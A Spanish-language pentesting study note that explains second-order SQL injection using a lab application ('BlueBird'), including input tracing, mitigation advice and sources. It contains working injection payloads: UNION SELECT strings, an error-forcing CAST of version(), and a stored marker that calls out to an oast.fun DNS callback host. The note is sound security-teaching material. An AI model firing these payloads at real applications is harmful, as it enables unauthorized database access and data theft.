---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "El payload se almacena de forma segura y detona sin sanear en una consulta posterior: por qué ningún escáner lo ve y cómo cazarlo con marcadores"
Fecha de actualización: 2026-12-10
Nota previa: "[[06 - SQL Injection basada en errores]]"
Nota siguiente: "[[08 - PostgreSQL lectura y escritura de archivos]]"
Area: "[[SQLi Avanzado.base|SQLi Avanzado]]"
---
La SQLi de **segundo orden** ocurre cuando la entrada del usuario se **almacena** de forma segura y, **más tarde**, se usa sin sanear en otra consulta. <mark style="background: #ADCCFFA6;">El payload no se inyecta y detona en la misma petición, sino en dos pasos separados</mark>: primero se guarda, después se dispara desde otra funcionalidad. Es de los SQLi que más sobreviven en aplicaciones modernas, precisamente porque es difícil de detectar.

# El modelo mental: source y sink desacoplados

Toda SQLi es un dato (`source`) que llega a una consulta (`sink`). En la SQLi de primer orden, source y sink están en **la misma petición**, así que ves el efecto al instante. <mark style="background: #8000E1A6;">En la de segundo orden, el `source` (un `UPDATE`/`INSERT`) y el `sink` (un `SELECT` posterior) están en peticiones distintas, a endpoints distintos, quizá separados por horas</mark>. Entre medias, el dato ha pasado por la base de datos, que lo almacena tal cual —incluida tu comilla—.

Esto rompe el supuesto sobre el que se construyen casi todos los escáneres: "envío payload, miro la respuesta". Aquí la respuesta al `UPDATE` es `200 OK, perfil guardado`; el efecto ocurre en otra parte.

# La tercera vulnerabilidad de BlueBird (`/profile`)

El endpoint `/profile/{id}` ejecuta dos consultas:

```java
// 1) Segura: parametrizada
sql = "SELECT username, name, description, email, id FROM users WHERE id = ?";
user = jdbcTemplate.queryForObject(sql, new Object[]{id}, ...);

// 2) Vulnerable: concatena el email obtenido de la consulta anterior
sql = "SELECT ... FROM posts JOIN users ... WHERE email = '" + user.getEmail() + "' ORDER BY ...";
```

<mark style="background: #FFB8EBA6;">El `email` no viene directo de la petición, sino de la base de datos</mark> (resultado de la primera query). Aun así es vulnerable: se concatena. Si controlamos el `email` almacenado, controlamos esa segunda consulta.

# Input tracing: ¿dónde se guarda el email?

La clave de detectar second-order es **rastrear el origen** del dato. ¿Dónde se puede fijar el `email`? Se busca un `UPDATE` que lo modifique:

```shell-session
$ grep -irnE 'UPDATE.*email' .
ProfileController.java:70: sql = "UPDATE users SET name = ?, description = ?, email = ?";
```

El endpoint `/profile/edit` permite cambiar el email del usuario logueado. <mark style="background: #8000E1A6;">Crucialmente, ese `UPDATE` está **parametrizado** (seguro al escribir)</mark> —no hay inyección al guardar—. La inyección ocurre al **leer** ese valor en `/profile`. Dos funcionalidades distintas: una almacena, otra detona.

# Cazarlo en caja negra: el marcador único

Sin el código, el truco profesional es **sembrar marcadores** y luego recorrer la aplicación buscándolos. El procedimiento:

1. En **cada** campo que acepte texto persistente (nombre, email, descripción, dirección, nombre de empresa), guarda un valor único e irrompible que incluya los tres ingredientes de una SQLi y un identificador:
   ```text
   zqx1'||(SELECT '')||'
   zqx2'-- -
   ```
   Un identificador distinto por campo (`zqx1`, `zqx2`…) te dirá **cuál** detonó.
2. **Navega toda la app** después: cada panel, informe, export, página de admin, email generado. El payload puede detonar en un sitio que ni usas.
3. Mejor aún, incluye un **marcador OOB** (un callback [[09 - Exfiltración Out-of-Band por DNS|DNS a interactsh]]) dentro del payload almacenado: `...||(SELECT ...)||'.zqx1.oast.fun`. Si el callback llega días después desde un `cron` nocturno, acabas de encontrar un second-order que ningún escaneo síncrono vería.

<mark style="background: #FF5582A6;">El error-based es tu mejor amigo aquí</mark>: un payload almacenado que fuerza un error de conversión hace que el second-order se manifieste como un 500 visible en lugar de un efecto silencioso. Sembrar `'||CAST((SELECT version()) AS INT)||'` y ver un 500 en el panel de admin confirma el sink al instante.

# Explotación: dos peticiones

1. **Almacenar**: en `/profile/edit`, poner el payload como email. La query objetivo devuelve posts, así que un `UNION` encaja:
   ```sql
   ' UNION SELECT 1,2,3,4,5--
   ```
2. **Disparar**: cargar `/profile/{id}`, que ejecuta la consulta vulnerable con el email almacenado.

Al dispararlo, los [[04 - Búsqueda de errores SQL en los logs|logs]] revelan `UNION types character varying and integer cannot be matched`. Se ajustan los tipos:

```sql
' UNION SELECT '1','2','3','4',5--
```

<mark style="background: #FFB86CA6;">Igualar los tipos de columna (no solo el número) es esencial en motores estrictos como PostgreSQL</mark>.

> [!important]+
> <mark style="background: #FF5582A6;">Por qué el second-order perdura en 2026</mark>: los escáneres y muchos pentests prueban cada parámetro de forma aislada y observan la respuesta **inmediata**. El second-order no produce efecto inmediato y se manifiesta en otra petición, a otro endpoint. Detectarlo exige **conectar** la funcionalidad que almacena con la que consume —manualmente o con [[02 - Búsqueda de strings en el código|SAST/taint analysis]]—. Por eso la revisión white-box y el *input tracing* son tan valiosos, y por eso en bug bounty es un hallazgo bien pagado.

> [!info]+
> Casos reales típicos: un `username` del registro (parametrizado) usado luego en una query de logging concatenada; un campo de perfil reflejado en un panel de administración; datos importados de una API externa o de un CSV; una cabecera `User-Agent` guardada y releída en un dashboard de analítica. La defensa: <mark style="background: #8000E1A6;">tratar **todo** dato como no confiable, también el que viene de la propia base de datos</mark> —parametrizar siempre, incluso al releer—. Parametrizar la **entrada** no protege la **salida**: es el punto que la [[09 - Mitigación de SQL Injection|nota de mitigación]] subraya.

Más allá de extraer datos, con privilegios PostgreSQL permite tocar el sistema de ficheros: [[08 - PostgreSQL lectura y escritura de archivos]].

> [!info]+ Fuentes
> - [PortSwigger — Second-order SQL injection](https://portswigger.net/kb/issues/00100210_sql-injection-second-order) (definición y detección)
> - [OWASP WSTG — Testing for Stored SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection) (metodología de marcadores)
